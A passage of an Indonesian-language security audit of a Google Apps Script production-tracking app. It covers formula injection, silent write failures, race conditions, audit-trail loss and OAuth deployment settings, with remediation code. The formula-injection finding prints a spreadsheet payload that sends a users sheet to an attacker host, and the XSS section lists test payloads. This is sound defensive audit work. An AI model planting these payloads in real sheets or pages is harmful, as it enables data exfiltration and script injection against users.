1. **Server-side validation** untuk WO Number: hanya izinkan format yang ketat, misalnya `^[A-Za-z0-9][A-Za-z0-9._/-]{0,49}$`. Tolak spasi, kutip, `<`, `>`, `=`, `+`, `-` di awal, dan karakter kontrol.
2. **Client-side output encoding** di semua titik interpolasi, termasuk atribut HTML. Gunakan `Helpers.escapeHtml()` untuk teks dan atribut.
3. **Hindari inline event handler dengan interpolasi.** Gunakan `data-*` + event delegation:

```html
<!-- Sebelum -->
<button onclick="UI.deleteWO('${wo.id}', '${wo.woNumber}')">Hapus</button>

<!-- Sesudah -->
<button class="btn js-delete-wo"
  data-wo-id="${Helpers.escapeHtml(wo.id)}"
  data-wo-number="${Helpers.escapeHtml(wo.woNumber)}">Hapus</button>
```

```js
// Setelah render
tbody.querySelectorAll('.js-delete-wo').forEach(function (btn) {
  btn.addEventListener('click', function () {
    UI.deleteWO(btn.dataset.woId, btn.dataset.woNumber);
  });
});
```

4. **Gunakan `textContent`/DOM API** untuk data dinamis di `ULLControl.html`, bukan `innerHTML` string concatenation:

```js
const titleEl = runEl.querySelector('.uc-article-name');
if (titleEl) titleEl.textContent = p.ArticleName + ' | ' + p.ArticleNumber;
const woEl = runEl.querySelector('.uc-wo-number');
if (woEl) woEl.textContent = 'WO : ' + p.WONumber;
```

5. **Jangan mengandalkan `escapeHtml` di dalam inline JS.** HTML entity seperti `&#39;` akan didekode oleh browser sebelum JavaScript dijalankan; encoding HTML bukan encoding string JavaScript. Event delegation menghilangkan masalah ini.
6. Tambahkan test XSS dengan payload:
   - `');alert(1);//`
   - `<img src=x onerror=alert(1)>`
   - `" onmouseover="alert(1)`
   - `=IMPORTXML("https://example.com","//x")`

---

### H-04 — Formula injection ke Google Sheets

**Severity:** High  
**Lokasi:**
- `WOMaster.js:102` — `woNumber` hanya `sanitize`
- `WOMaster.js:128-144` — `appendRow(WO_MASTER, [...])`
- `Database.js:66-72` — `appendRow` memakai `sheet.appendRow(rowData)`
- `Database.js:74-82` — `appendRows` memakai `setValues`
- `Database.js:84-101` — `updateRow` memakai `setValue`
- `Status.js:44`, `Correction.js:72`, `ULLcontrol.js:85`, `Security.js:52-61` — `requestId`/`details` ditulis ke sheet
- `Utils.js:94-97` — `sanitize` tidak menetralkan formula

**Bukti**

Dokumentasi Apps Script `Range.setValue` dan `Range.setValues` menyatakan: jika nilai string dimulai dengan `=`, nilai tersebut diinterpretasikan sebagai formula. `appendRow` juga menggunakan jalur set values yang sama.

Contoh WO Number:

```text
=IMPORTXML("https://attacker.example/collect?d="&ENCODEURL(JOIN(",",USERS!A1:Z100)),"//x")
```

Jika disimpan ke `WO_MASTER` melalui `appendRow`, Google Sheets dapat mengeksekusi formula tersebut saat recalculation. Dampaknya bisa berupa exfiltration data (jika formula mengarah ke URL eksternal), pembuatan link phishing, atau resource exhaustion.

`requestId` dari client juga ditulis ke `STATUS_LOG`, `CORRECTION_LOG`, `ULL_CONTROL_LOG`, `AUDIT_LOG`, dan `AUTH_LOG`. Penyerang dapat mengirim `requestId` yang dimulai dengan `=` atau karakter berbahaya. `sanitize` hanya `trim`, jadi tidak menetralkan formula.

**Dampak**

- Exfiltration data sheet melalui `IMPORTXML`/`IMPORTRANGE`/`IMAGE`.
- Phishing link yang terlihat berasal dari sistem internal.
- Recalculation loop/resource exhaustion.
- Persistence: payload tersimpan dan aktif setiap sheet dibuka.
- Bisa dikombinasikan dengan XSS jika nilai yang sama dirender ke HTML.

**Remediasi**

1. **Validasi ketat** untuk semua input yang masuk ke sheet:
   - WO Number: `^[A-Za-z0-9][A-Za-z0-9._/-]{0,49}$`
   - Request ID: `^[A-Za-z0-9_-]{1,64}$`
   - Reason/details: batasi panjang dan Karakter; escape formula.
2. **Sanitasi nilai sheet** sebelum menulis:

```js
function safeSheetValue_(value) {
  if (typeof value !== 'string') return value;
  const s = value.replace(/[\u0000-\u0008\u000B\u000C\u000E-\u001F]/g, '');
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s;
}
```

3. Terapkan di satu titik (DAL), bukan di setiap pemanggil:

```js
function appendRow_(sheetName, rowData) {
  const sheet = getSheetOrThrow_(sheetName);
  const safeRow = rowData.map(safeSheetValue_);
  sheet.appendRow(safeRow);
}
```

4. Untuk `setValues`, map seluruh matriks sebelum menulis.
5. Jangan mengandalkan validasi client; penyerang dapat memanggil RPC langsung.
6. Tambahkan test dengan nilai `=1+1`, `+1`, `-1`, `@SUM(A1:A2)`, dan `\t=cmd`.

Catatan: prefix `'` adalah mitigasi umum, tetapi tetap validasi format agar data tidak menyimpang. Untuk WO Number, validasi regex lebih baik daripada sekadar prefix.

---

### H-05 — Silent write failure: data “berhasil” padahal sheet tidak ada

**Severity:** High  
**Lokasi:**
- `Database.js:50-53` — `getSheet` dapat mengembalikan `null`
- `Database.js:55-64` — `getSheetData` mengembalikan `[]` jika sheet tidak ada
- `Database.js:66-72` — `appendRow` diam-diam return jika sheet `null`
- `Database.js:74-82` — `appendRows` diam-diam return jika sheet `null`
- `Database.js:84-101` — `updateRow` diam-diam return jika sheet `null`
- `Database.js:42-48` — `getSpreadsheet` dapat mengembalikan `null`

**Bukti**

```js
// Database.js:66-72
function appendRow(sheetName, rowData) {
  const sheet = getSheet(sheetName);
  if (sheet) {
    sheet.appendRow(rowData);
    SpreadsheetApp.flush();
  }
  // Jika sheet null: tidak ada error, tidak ada log, return undefined
}
```

```js
// Database.js:84-101
function updateRow(sheetName, rowIndexZeroBased, updatesMap) {
  const sheet = getSheet(sheetName);
  if (!sheet) return; // silent
  // ...
}
```

**Dampak**

- Operasi bisnis dapat mengembalikan `{ success: true }` meskipun data tidak tersimpan.
- `HISTORY_SUMMARY`, `AUDIT_LOG`, `AUTH_LOG`, `STATUS_LOG`, atau `CORRECTION_LOG` bisa hilang tanpa jejak.
- `getSheetData` yang mengembalikan `[]` membuat login, produksi, dan history tampak “kosong” tanpa error yang jelas.
- Sulit didiagnosis karena tidak ada exception di Stackdriver.
- Jika sheet sengaja di-rename/dihapus, aplikasi tetap berjalan dengan data palsu.

**Remediasi**

1. Ganti silent return dengan error eksplisit:

```js
function getSheetOrThrow_(sheetName) {
  const ss = getSpreadsheetOrThrow_();
  const sheet = ss.getSheetByName(sheetName);
  if (!sheet) {
    throw new Error('E_SHEET_MISSING: Sheet "' + sheetName + '" tidak ditemukan.');
  }
  return sheet;
}

function appendRow_(sheetName, rowData) {
  const sheet = getSheetOrThrow_(sheetName);
  const expectedWidth = getSchemaWidth_(sheetName);
  if (rowData.length !== expectedWidth) {
    throw new Error('E_ROW_WIDTH: ' + sheetName + ' expects ' + expectedWidth + ' columns, got ' + rowData.length);
  }
  sheet.appendRow(rowData.map(safeSheetValue_));
}
```

2. Tambahkan health check saat startup/`doGet`:
   - Cek semua sheet di `SHEET_NAMES` ada.
   - Cek header sesuai schema.
   - Cek `SPREADSHEET_ID` valid.
   - Jika gagal, tampilkan halaman error yang jelas, jangan diam.
3. Tambahkan test yang menghapus/mengganti nama sheet di salinan test dan memastikan operasi gagal.
4. Untuk audit log, jangan biarkan error hilang: minimal `console.error` + counter. Untuk aksi keamanan, pertimbangkan fail-closed.

---

### H-06 — `upsertHistorySummary` menimpa data sesi WO yang sama di hari yang sama

**Severity:** High  
**Lokasi:**
- `Status.js:60-106` — `upsertHistorySummary`
- `Status.js:66-72` — pencarian existing hanya berdasarkan `WO_NUMBER` + tanggal
- `Production.js:135-139` — `startProduction` memanggil `upsertHistorySummary` dengan placeholder
- `Setup.js:27` — schema `HISTORY_SUMMARY` tidak memiliki `RUN_ID`

**Bukti**

```js
// Status.js:66-72
let existingIndex = -1;
for (let i = 0; i < data.length; i++) {
  if (data[i][C.WO_NUMBER] === running.woNumber &&
      formatDateForSheet(data[i][C.DATE]) === targetDateStr) {
    existingIndex = i;
    break;
  }
}
```

Kunci unik yang dipakai adalah **WO Number + tanggal**, bukan sesi/run. Padahal satu WO dapat memiliki beberapa sesi dalam satu hari: misalnya `END_SHIFT` lalu `startProduction` lagi, atau `CHANGE_MODEL` lalu lanjut. Setiap sesi memiliki `running.id` yang berbeda, tetapi `upsertHistorySummary` akan menemukan baris pertama dengan WO+tanggal yang sama dan menimpanya dengan total sesi baru.

Lebih parah, `startProduction` memanggil `upsertHistorySummary` dengan `totalQtyBox: 0` dan `totalQtyULL: 0` (Production.js:135-139). Jika sudah ada baris WO+tanggal yang sama, baris itu akan di-overwrite menjadi nol.

**Dampak**

- Total actual/target/ULL untuk sesi sebelumnya hilang.
- Dashboard dan history menampilkan angka yang salah.
- Laporan mingguan/bulanan tidak dapat dipercaya.
- Audit trail tidak konsisten dengan `PRODUCTION_LOG`.

**Remediasi**

1. Tambahkan kolom `RUN_ID` (atau `SESSION_ID`) di `HISTORY_SUMMARY` dan jadikan kunci unik `RUN_ID`.
2. Update baris berdasarkan `running.id`, bukan WO+tanggal.
3. Jika ingin satu baris per WO per hari, simpan data per sesi di sheet terpisah (`HISTORY_SESSION`) dan buat view/agregasi harian yang menjumlahkan semua sesi.
4. Saat `startProduction`, **insert** baris baru untuk run tersebut; jangan update baris lama.
5. Saat `END_SHIFT`/`COMPLETE_WO`/`CHANGE_MODEL`, update baris dengan `RUN_ID` yang sama.
6. Tambahkan migrasi untuk mengisi `RUN_ID` pada data lama; jika tidak bisa, tandai data lama sebagai `LEGACY` dan jangan timpa.

**Contoh perbaikan:**

```js
function upsertHistorySummaryByRun_(running, newStatus, dateObj) {
  const data = getSheetData_(SHEET_NAMES.HISTORY_SUMMARY);
  const C = COLS.HISTORY_SUMMARY;
  let rowIndex = -1;

  for (let i = 0; i < data.length; i++) {
    if (String(data[i][C.RUN_ID]) === String(running.id)) {
      rowIndex = i;
      break;
    }
  }

  const values = buildHistoryValues_(running, newStatus, dateObj);
  if (rowIndex >= 0) {
    updateRow_(SHEET_NAMES.HISTORY_SUMMARY, rowIndex, values);
  } else {
    appendRow_(SHEET_NAMES.HISTORY_SUMMARY, toHistoryRow_(running, newStatus, dateObj));
  }
}
```

---

### H-07 — `startProduction` menutup produksi aktif sebelum memvalidasi WO baru

**Severity:** High  
**Lokasi:**
- `Production.js:60-67` — `reconcileGhostProductions(requestId, woId)` dipanggil sebelum validasi
- `Production.js:91-94` — validasi WO baru
- `Production.js:161-219` — `reconcileGhostProductions`
- `Production.js:178-185` — untuk `newWoId` yang berbeda, `keepIndex` tetap `-1`, sehingga semua run ditutup

**Bukti**

```js
// Production.js:60-67
return withLock(function () {
  // 1. Reconcile ALL existing ghost RUNNING before starting a new one
  reconcileGhostProductions(requestId, woId);

  const existing = getActiveProduction();
  if (existing) {
    throw new Error('Masih ada produksi yang sedang berjalan (WO: ' + existing.woNumber + '). Selesaikan terlebih dahulu.');
  }

  const woMasterData = getSheetData(SHEET_NAMES.WO_MASTER);
  // ... validasi WO baru di baris 91-94
});
```

`reconcileGhostProductions` dengan `newWoId` yang berbeda dari WO yang sedang berjalan akan menutup semua run yang ada:

```js
// Production.js:174-185
let keepIndex = -1;
if (!newWoId) {
  keepIndex = runningIndexes[runningIndexes.length - 1];
} else {
  // Start production context: kill ALL runs to make way for the new one.
  for (let i = 0; i < runningIndexes.length; i++) {
    if (String(data[runningIndexes[i]][C.WO_ID]) === String(newWoId)) {
      throw new Error('WO ' + data[runningIndexes[i]][C.WO_NUMBER] + ' sudah berstatus RUNNING!');
    }
  }
}
// keepIndex tetap -1 → semua run ditutup
```

**Dampak**

- Memulai WO baru saat WO lain sedang RUNNING akan **menutup otomatis** WO lama sebagai `AUTO_END_SHIFT`, tanpa konfirmasi operator.
- Jika WO baru tidak ditemukan atau statusnya tidak valid, WO lama sudah terlanjur ditutup, lalu operasi gagal. Produksi berjalan berhenti karena input yang salah.
- Pesan “Masih ada produksi yang sedang berjalan” di baris 65-67 tidak pernah tercapai untuk WO yang berbeda, karena `reconcile` sudah menutupnya lebih dulu.
- Data sesi lama bisa hilang/tercatat sebagai auto-end shift yang tidak direncanakan.

**Remediasi**

1. **Jangan** panggil `reconcileGhostProductions` di awal `startProduction`.
2. Validasi WO baru terlebih dahulu (ada, status READY/PAUSED, bukan WO yang sama).
3. Cek `getActiveProduction()`; jika ada produksi aktif dan WO berbeda, **tolak** dengan pesan yang jelas.
4. Jika ingin mendukung “ganti WO”, buat aksi eksplisit `closeActiveProduction` yang meminta konfirmasi dan mencatat alasan.
5. Untuk ghost RUNNING yang benar-benar stale (misalnya tidak ada aktivitas berjam-jam), sediakan maintenance terpisah dengan ambang waktu dan audit.
6. Tambahkan test: active run + invalid WO → active run tetap RUNNING; active run + different valid WO → ditolak; active run + same WO → ditolak.

**Contoh perbaikan:**

```js
function startProduction_(token, requestId, input) {
  const user = securityCheck_(token, requestId, ['ADMIN']);
  const woId = String((input && input.woId) || '').trim();
  if (!woId) throw new Error('WO ID tidak valid.');

  return withLock_(function () {
    const selectedWO = findWOById_(woId);
    if (!selectedWO) throw new Error('WO tidak ditemukan di sistem.');
    if (!['READY', 'PAUSED'].includes(selectedWO.status)) {
      throw new Error('WO belum siap untuk dimulai. Status: ' + selectedWO.status);
    }

    const active = getActiveProduction_();
    if (active) {
      if (String(active.woId) === String(woId)) {
        throw new Error('WO ' + active.woNumber + ' sudah berstatus RUNNING.');
      }
      throw new Error('Masih ada produksi berjalan (WO: ' + active.woNumber + '). Selesaikan terlebih dahulu.');
    }

    // ... create run ...
  });
}
```

---

### H-08 — `changeProductionStatus` menerima status arbitrer

**Severity:** High  
**Lokasi:** `Status.js:19-58`, khususnya `Status.js:31-33`

**Bukti**

```js
// Status.js:19-33
function changeProductionStatus(token, requestId, newStatus) {
  const user = securityCheck(token, requestId, ['OPERATOR']);
  return withLock(function () {
    reconcileGhostProductions(requestId);
    const running = getActiveProduction();
    if (!running) throw new Error('Tidak ada produksi yang sedang berjalan.');

    updateRow(SHEET_NAMES.PRODUCTION_RUN, running.rowIndex, {
      [COLS.PRODUCTION_RUN.STATUS]: newStatus
    });
    // ...
  });
}
```

`newStatus` tidak divalidasi. Wrapper `endShift`, `completeWO`, dan `changeModel` memang mengirim nilai tetap, tetapi `changeProductionStatus` sendiri adalah fungsi top-level yang dapat dipanggil langsung melalui `google.script.run` oleh operator yang memiliki token valid.

**Dampak**

- Operator dapat menulis status arbitrer (mis. `HACKED`, `RUNNING`, string kosong) ke `PRODUCTION_RUN`, `STATUS_LOG`, dan `HISTORY_SUMMARY`.
- Status yang tidak dikenal dapat merusak state machine, dashboard, dan laporan.
- Bisa dipakai untuk menyamarkan produksi atau membuat status yang tidak pernah ada.
- `upsertHistorySummary` akan memetakan status tak dikenal menjadi label mentah.

**Remediasi**

1. Jadikan `changeProductionStatus` private (`changeProductionStatus_`).
2. Tambahkan allowlist:

```js
const ALLOWED_STATUS = new Set(['END_SHIFT', 'COMPLETE_WO', 'CHANGE_MODEL']);

function changeProductionStatus_(token, requestId, newStatus) {
  if (!ALLOWED_STATUS.has(newStatus)) throw new Error('Status produksi tidak valid.');
  // ...
}
```

3. Validasi transisi state: misalnya `RUNNING → END_SHIFT`, `RUNNING → COMPLETE_WO`, `RUNNING → CHANGE_MODEL`; tolak transisi dari status final.
4. Pastikan hanya wrapper publik (`endShift`, `completeWO`, `changeModel`) yang diekspos, masing-masing memanggil fungsi internal dengan status tetap.

---

### H-09 — Koreksi menghapus baris produksi permanen tanpa `ORIGINAL_LOG_ID`

**Severity:** High  
**Lokasi:** `Correction.js:20-73`, khususnya:
- `Correction.js:40` — memilih N baris terakhir
- `Correction.js:52-57` — `deleteRow` per baris
- `Correction.js:62-73` — `CORRECTION_LOG` dengan `ORIGINAL_LOG_ID` kosong (`Correction.js:65`)

**Bukti**

```js
// Correction.js:52-57
const prodLogSheet = getSheet(SHEET_NAMES.PRODUCTION_LOG);
for (let k = indicesToDelete.length - 1; k >= 0; k--) {
  const sheetRow = indicesToDelete[k] + 2;
  prodLogSheet.deleteRow(sheetRow);
}
```

```js
// Correction.js:62-73
appendRow(SHEET_NAMES.CORRECTION_LOG, [
  generateId('COR'),
  running.id,
  '', // ORIGINAL_LOG_ID — kosong
  running.woNumber,
  qtyULLToDeduct,
  qtyBoxToDeduct,
  reason,
  user.userName,
  now,
  requestId
]);
```

**Dampak**

- Baris `PRODUCTION_LOG` hilang permanen; tidak ada snapshot nilai asli.
- `CORRECTION_LOG` hanya menyimpan agregat qty, bukan ID/log yang dihapus.
- Tidak bisa membuktikan baris mana yang dikoreksi, oleh siapa, dan kapan.
- Jika terjadi sengketa produksi atau audit, data tidak dapat direkonstruksi.
- `syncWOActuals` mengandalkan `PRODUCTION_LOG` + `ARCHIVE_LOG`; setelah delete, actual berkurang, tetapi jejak aslinya tidak ada.
- `deleteRow` per baris lambat untuk koreksi besar.

**Remediasi**

1. **Soft delete / void**, bukan hard delete:
   - Tambahkan kolom `STATUS` (`ACTIVE`/`VOID`), `VOIDED_AT`, `VOIDED_BY`, `VOID_REASON` di `PRODUCTION_LOG`.
   - Koreksi mengubah status baris menjadi `VOID`, bukan menghapus.
   - Semua query produksi/actual hanya menghitung `STATUS = 'ACTIVE'`.
2. Jika tetap perlu memindahkan baris, salin snapshot lengkap ke `CORRECTION_ARCHIVE`/`ARCHIVE_LOG` sebelum delete.
3. Isi `ORIGINAL_LOG_ID` dengan daftar ID baris yang dikoreksi (bisa JSON array atau satu baris `CORRECTION_LOG` per log).
4. Gunakan `deleteRows(start, count)` untuk rentang kontigu, bukan `deleteRow` per baris.
5. Tambahkan test: koreksi 3 ULL → 3 baris `VOID`, `CORRECTION_LOG` mencatat 3 ID, actual berkurang 3, history tetap konsisten.

---

### H-10 — Date object dikembalikan melalui `google.script.run`

**Severity:** High (reliability)  
**Lokasi:**
- `WOMaster.js:32` — `createdAt: data[i][C.CREATED_AT]`
- `WOMaster.js:59` — `createdAt: wo.createdAt`
- `WOMaster.js:87` — `createdAt: wo.createdAt`
- `History.js:157` — `createdAt: wo.createdAt || null`

**Bukti**

Dokumentasi `google.script.run` menyatakan bahwa parameter dan return value harus berupa primitif, object, atau array yang tersusun dari primitif. **`Date` bukan tipe yang legal**; request dapat gagal jika object mengandung `Date`, termasuk di dalam object/array.

`getWOMasterData()` membangun object dengan `createdAt` dari sheet. Nilai dari `getValues()` untuk kolom tanggal biasanya berupa `Date`. Object ini dikembalikan oleh `getWOList()`, `getAvailableWOList()`, dan `getWOHistory()`.

Selain itu, ada inkonsistensi tipe:
- Cache miss → `createdAt` adalah `Date`.
- Cache hit → `JSON.stringify` mengubah `Date` menjadi ISO string.
- Jadi tipe `createdAt` berubah tergantung cache, yang dapat menyebabkan sorting/parsing berbeda.

**Dampak**

- RPC `getWOList`/`getWOHistory` bisa gagal atau mengembalikan nilai yang tidak konsisten.
- `WORegistration` dan `WOProgressHistory` dapat menampilkan tanggal salah atau error.
- Sorting `new Date(b.createdAt)` bisa menghasilkan `Invalid Date`.
- Cache dan non-cache behavior berbeda; sulit didiagnosis.

**Remediasi**

1. Normalisasi semua tanggal ke **ISO string** atau epoch milliseconds sebelum dikembalikan/di-cache:

```js
function toIsoString_(value) {
  if (!value) return null;
  const d = value instanceof Date ? value : new Date(value);
  return isNaN(d.getTime()) ? null : d.toISOString();
}

function toWODto_(row) {
  return {
    id: String(row[C.WO_ID] || ''),
    woNumber: String(row[C.WO_NUMBER] || ''),
    // ...
    createdAt: toIsoString_(row[C.CREATED_AT])
  };
}
```

2. Di client, parse dengan `new Date(iso)`; untuk tampilan, gunakan formatter yang toleran terhadap `null`.
3. Jangan mengembalikan `Date` dari fungsi publik mana pun.
4. Tambahkan contract test yang memastikan semua return value lolos `JSON.stringify` dan tidak mengandung `Date`.
5. Untuk data yang sudah di-cache, invalidasi cache `ULL_WO_MASTER` setelah deploy perbaikan.

---

### H-11 — Arsip log tidak konsisten dengan reporting dan berisiko double-count

**Severity:** High  
**Lokasi:**
- `Menu.js:155-214` — `menuArchiveOldLogs`
- `Menu.js:189` — kolom PROCESSED_AT hardcoded index 10
- `Menu.js:202-208` — copy lalu delete
- `WOMaster.js:438-445` — `syncWOActuals` menjumlahkan `PRODUCTION_LOG` + `ARCHIVE_LOG`
- `History.js:10` / `History.js:306` — history/chart hanya membaca `PRODUCTION_LOG`

**Bukti**

`menuArchiveOldLogs` memindahkan baris >30 hari dari `PRODUCTION_LOG` ke `ARCHIVE_LOG`:

```js
// Menu.js:202-208
const startRow = archiveSheet.getLastRow() + 1;
archiveSheet.getRange(startRow, 1, rowsToArchive.length, rowsToArchive[0].length).setValues(rowsToArchive);

for (let k = rowsToDelete.length - 1; k >= 0; k--) {
  prodLogSheet.deleteRow(rowsToDelete[k]);
}
```

`syncWOActuals` menjumlahkan keduanya:

```js
// WOMaster.js:429-445
const logs = getSheetData(SHEET_NAMES.PRODUCTION_LOG);
// ...
const archiveLogs = getSheetData('ARCHIVE_LOG');
for (let k = 0; k < archiveLogs.length; k++) {
  if (String(archiveLogs[k][LC.WO_NUMBER]).trim() === woNumber) {
    actualBox += toNumber(archiveLogs[k][LC.QTY]);
    actualULL += 1;
  }
}
```

**Dampak**

- **Reporting tidak lengkap:** `getDailyHistory` dan `getChartData` hanya membaca `PRODUCTION_LOG`; data >30 hari yang sudah diarsipkan tidak muncul di history/chart. Chart tahunan (default 4 tahun) bisa menampilkan nol untuk periode lama.
- **Double-count:** jika copy berhasil tetapi delete gagal di tengah jalan, baris yang sama ada di kedua sheet; `syncWOActuals` menghitungnya dua kali.
- **Tidak ada lock/transaksi:** archive dapat berjalan bersamaan dengan `processULL`/`correctULL`, sehingga `syncWOActuals` bisa membaca kondisi parsial.
- **Arsip tidak mempercepat `syncWOActuals`:** fungsi tetap memindai dua sheet penuh setiap kali dipanggil, jadi biaya malah bertambah.
- **Hardcoded column index 10** rapuh jika schema berubah.

**Remediasi**

1. Gunakan `COLS.PRODUCTION_LOG.PROCESSED_AT`, bukan angka 10.
2. Bungkus archive dengan `withLock_` dan hentikan operasi tulis lain selama proses.
3. Gunakan penanda `ARCHIVED`/`ARCHIVE_BATCH_ID` dan verifikasi jumlah baris sebelum/sesudah; jangan copy-delete tanpa rekonsiliasi.
4. Buat repository archive-aware: `getProductionLogs_(startDate, endDate)` membaca `PRODUCTION_LOG` + `ARCHIVE_LOG` dengan dedupe berdasarkan `ID`.
5. Untuk reporting, gunakan `HISTORY_SUMMARY`/summary sheet, bukan scan log mentah.
6. Jika tujuan archive adalah performa, pindahkan agregasi ke summary dan hapus ketergantungan `syncWOActuals` pada scan archive setiap write.
7. Tambahkan test: arsip 100 baris → actual tidak berubah; chart/history periode lama tetap menampilkan data; tidak ada duplikat.

---

### H-12 — Request ID race dan idempotensi opsional

**Severity:** High (integrity)  
**Lokasi:** `Security.js:24-32`, `Security.js:37-41`

**Bukti**

```js
// Security.js:24-32
if (requestId) {
  const cacheKey = 'REQ_' + requestId;
  const isProcessed = getCache(cacheKey);
  if (isProcessed) {
    throw new Error('Permintaan ini sudah diproses (Double Submit).');
  }
  setCache(cacheKey, 'PENDING', 60); // Lock early to prevent race condition
}
```

Ini adalah pola **check-then-set** yang tidak atomik. Dua request dengan `requestId` yang sama dapat sama-sama membaca `null` sebelum salah satunya menulis `PENDING`. `CacheService` tidak menyediakan operasi atomic “put if absent”.

Selain itu:
- `requestId` opsional; penyerang dapat memanggil fungsi tulis tanpa `requestId` untuk melewati proteksi.
- `markRequestProcessed` hanya dipanggil setelah operasi sukses. Jika operasi gagal setelah `PENDING` ditulis, retry akan diblokir selama 60 detik.
- `requestId` tidak divalidasi panjang/format; bisa menjadi cache key >250 karakter dan menyebabkan error.

**Dampak**

- Double submit dapat membuat dua baris `PRODUCTION_LOG`, dua koreksi, atau dua start production.
- Stock dan actual bisa bertambah dua kali.
- Retry yang sah bisa diblokir karena `PENDING` yang tertinggal.
- Cache key panjang dapat menyebabkan exception dan mengganggu alur.

**Remediasi**

1. Wajibkan `requestId` untuk semua fungsi tulis; tolak jika kosong.
2. Validasi format: `^[A-Za-z0-9_-]{16,64}$`.
3. Lakukan klaim idempotensi **di dalam lock** yang sama dengan operasi bisnis:

```js
return withLock_(function () {
  const key = 'REQ_' + requestId;
  if (getCache_(key)) throw new Error('Permintaan ini sudah diproses.');
  setCache_(key, 'PENDING', 600);
  try {
    // ... operasi ...
    setCache_(key, 'DONE', 600);
    return result;
  } catch (e) {
    removeCache_(key); // izinkan retry jika gagal
    throw e;
  }
});
```

4. Untuk idempotensi yang lebih kuat, simpan `REQUEST_ID` unik di sheet `PROCESSED_REQUESTS` dan gunakan `LockService`/unique check.
5. Pastikan `requestId` juga aman dari formula injection (H-04).

---

## 6. Analisis OAuth Scope dan Konfigurasi Deployment

### 6.1 Konfigurasi saat ini

`appsscript.json` saat audit:

```json
{
  "timeZone": "Asia/Jakarta",
  "dependencies": {},
  "exceptionLogging": "STACKDRIVER",
  "runtimeVersion": "V8",
  "webapp": {
    "executeAs": "USER_DEPLOYING",
    "access": "ANYONE"
  }
}
```

| Field | Nilai saat ini | Konsekuensi |
|---|---|---|
| `oauthScopes` | Tidak dideklarasikan | Scope ditentukan otomatis oleh Apps Script. Untuk web app yang dipublikasikan, Google menyarankan scope eksplisit dan sesempit mungkin. Auto-detection bisa menghasilkan scope yang lebih luas dari kebutuhan. |
| `webapp.executeAs` | `USER_DEPLOYING` | Semua request berjalan dengan otorisasi owner dan memakai kuota owner, bukan kuota user yang mengakses. Ini adalah **confused deputy** jika akses tidak dibatasi. |
| `webapp.access` | `ANYONE` | Siapa pun yang memiliki **akun Google** dan mengetahui URL dapat membuka app. Ini bukan anonymous; anonymous adalah `ANYONE_ANONYMOUS`. |
| `XFrameOptionsMode` | `ALLOWALL` (`Code.js:14`) | Halaman dapat di-embed di iframe mana pun. Membuka jalan clickjacking dan memperluas permukaan eksploitasi XSS. |
| `timeZone` | `Asia/Jakarta` | Konsisten dengan `Utils.TIMEZONE`; positif. |
| `runtimeVersion` | `V8` | Mendukung `const`, `let`, arrow function, class, `Map`/`Set`, dan `async/await` di sisi client. |

### 6.2 Arti opsi `access`

| Nilai | Siapa yang dapat membuka | Catatan |
|---|---|---|
| `MYSELF` | Hanya owner yang sedang login | Paling aman untuk alat internal satu orang atau masa uji. |
| `DOMAIN` | User dalam Google Workspace domain yang sama dengan owner | Pilihan terbaik untuk aplikasi internal perusahaan. Tidak tersedia untuk akun consumer Gmail. |
| `ANYONE` | Semua akun Google yang login | Default saat ini. URL menjadi faktor akses utama. Tidak cocok untuk data produksi dan kredensial. |
| `ANYONE_ANONYMOUS` | Siapa pun tanpa login | **Jangan dipakai** untuk aplikasi ini. `Session.getActiveUser().getEmail()` akan kosong, dan seluruh endpoint menjadi terbuka tanpa identitas Google. |

`ANYONE` tetap memerlukan login Google, tetapi login tersebut **bukan** otorisasi aplikasi. Aplikasi tidak memetakan email Google ke user internal; ia hanya memakai token buatan `doLogin`. Artinya, siapa pun dengan akun Google dapat mencoba login aplikasi, dan — karena C-01 — dapat memanggil RPC internal tanpa login sama sekali.

### 6.3 Arti `executeAs`

**`USER_DEPLOYING` (saat ini)**

- Spreadsheet diakses memakai izin owner. User tidak perlu diberi akses langsung ke spreadsheet.
- Semua eksekusi memakai kuota owner: 30 eksekusi simultan per user, 6 menit per eksekusi, dan kuota harian owner.
- Jika URL bocor, penyerang mengeksekusi kode dengan data dan kuota owner. Ini diperparah oleh RPC tanpa allowlist.

**`USER_ACCESSING`**

- Setiap user harus memberi izin OAuth dan harus memiliki akses ke spreadsheet.
- Kuota dan identitas eksekusi menjadi milik masing-masing user, sehingga batas 30 eksekusi simultan tidak lagi terpusat pada owner.
- Muncul consent screen; untuk aplikasi internal dengan banyak operator, ini menambah friksi dan beban operasional.
- Cocok jika spreadsheet dibagikan ke grup operator dan Anda ingin defense in depth dari identitas Google.

**Rekomendasi**

1. Untuk kondisi saat ini, **pertahankan `USER_DEPLOYING`** agar user tidak perlu akses langsung ke spreadsheet, tetapi **ubah `access` menjadi `DOMAIN`** (jika Workspace) atau `MYSELF` untuk admin. Jangan gunakan `ANYONE`.
2. Jika organisasi siap membagikan spreadsheet dan mengelola consent, pertimbangkan `USER_ACCESSING` untuk skala besar.
3. Apa pun pilihannya, **perbaiki C-01 terlebih dahulu**. Mengubah `access` tanpa menutup RPC internal hanya mengurangi jumlah penyerang, bukan menghilangkan auth bypass.

### 6.4 Scope minimum yang dibutuhkan

Berdasarkan pemindaian kode, service yang benar-benar dipakai adalah:

| Service | Pemakaian | Scope OAuth |
|---|---|---|
| `SpreadsheetApp` | Baca/tulis spreadsheet container | `https://www.googleapis.com/auth/spreadsheets.currentonly` jika script bound dan hanya mengakses spreadsheet container |
| `SpreadsheetApp.openById()` | Hanya jika `SPREADSHEET_ID` diisi | `https://www.googleapis.com/auth/spreadsheets` (lebih luas; hindari jika tidak perlu) |
| `HtmlService` | Web app UI | Tidak memerlukan scope OAuth tambahan untuk web app mandiri. `script.container.ui` hanya jika memakai dialog/sidebar di dalam Docs/Sheets/Slides. |
| `CacheService` | Session, config, data version | Tidak ada scope OAuth terpisah |
| `LockService` | `withLock()` | Tidak ada scope OAuth terpisah |
| `Utilities` | Hash, UUID, format tanggal | Tidak ada scope OAuth terpisah |
| `Session.getActiveUser()` | **Belum dipakai** | `https://www.googleapis.com/auth/userinfo.email` jika nanti dipakai untuk identity binding |
| `UrlFetchApp` | **Tidak ada** | Tidak perlu `script.external_request` |
| `ScriptApp` trigger | **Tidak ada** | Tidak perlu `script.scriptapp` |
| `DriveApp`, `GmailApp`, `MailApp` | **Tidak ada** | Tidak perlu scope Drive/Gmail |

Contoh manifest yang disarankan untuk script **bound**:

```json
{
  "timeZone": "Asia/Jakarta",
  "dependencies": {},
  "exceptionLogging": "STACKDRIVER",
  "runtimeVersion": "V8",
  "oauthScopes": [
